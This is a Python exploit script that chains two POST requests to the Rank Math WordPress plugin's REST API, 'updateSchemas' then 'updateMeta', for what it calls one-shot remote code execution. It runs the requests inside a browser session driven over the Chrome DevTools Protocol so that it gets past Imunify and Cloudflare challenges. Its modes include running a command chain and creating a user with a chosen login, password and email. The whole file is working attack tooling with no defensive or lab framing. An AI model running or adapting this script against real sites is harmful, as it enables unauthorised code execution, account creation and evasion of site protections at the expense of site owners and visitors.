#!/usr/bin/env python3
"""Challenge-aware one-shot RCE channel: same two POSTs, executed inside the
CDP browser context that cleared Imunify/Cloudflare.

usage: python3 rce_cdp.py BASE --cdp-port 9402 chain 'current,printf' 'HELLO'
       python3 rce_cdp.py BASE --cdp-port 9402 user LOGIN PASS EMAIL
"""
import argparse
import importlib.util
import json
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("wrb", os.path.join(HERE, "wp_rm_batch.py"))
wrb = importlib.util.module_from_spec(spec)
spec.loader.exec_module(wrb)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("mode_args", nargs=argparse.REMAINDER)
    ap.add_argument("--cdp-port", type=int, default=9402)
    ap.add_argument("--objectid", type=int, default=1)
    ap.add_argument("--php", default="php")
    a = ap.parse_args()
    if not a.mode_args:
        sys.exit("need mode args: chain ... | sleep N | user LOGIN PASS EMAIL")
    lane = wrb.CDPLane(a.cdp_port)
    if not lane.solve(a.base):
        sys.exit("challenge not cleared in browser")
    out = subprocess.check_output([a.php, os.path.join(HERE, "gen_payload.php")] + a.mode_args,
                                  stderr=subprocess.PIPE)
    body = json.loads(out)
    body["objectID"] = a.objectid
    s1, t1 = lane.fetch(a.base, "POST", "/wp-json/rankmath/v1/updateSchemas", body)
    print("[1] %s %s" % (s1, (t1 or "")[:300]))
    try:
        mid = json.loads(t1)["new-1"]
    except Exception:
        # permalink-less REST: /?rest_route=/rankmath/v1/...
        s1, t1 = lane.fetch(a.base, "POST", "/?rest_route=/rankmath/v1/updateSchemas", body)
        print("[1b] %s %s" % (s1, (t1 or "")[:300]))
        try:
            mid = json.loads(t1)["new-1"]
        except Exception:
            sys.exit("no meta id")
        prefix = "/?rest_route=/rankmath/v1/"
    else:
        prefix = "/wp-json/rankmath/v1/"
    meta = {"objectType": body["objectType"], "objectID": a.objectid,
            "meta": {"rank_math_delete_schema-%s" % mid: "1"}}
    s2, t2 = lane.fetch(a.base, "POST", prefix + "updateMeta", meta)
    print("[2] mid=%s %s" % (mid, (t2 or "")[:1200]))
    lane.close()


if __name__ == "__main__":
    main()
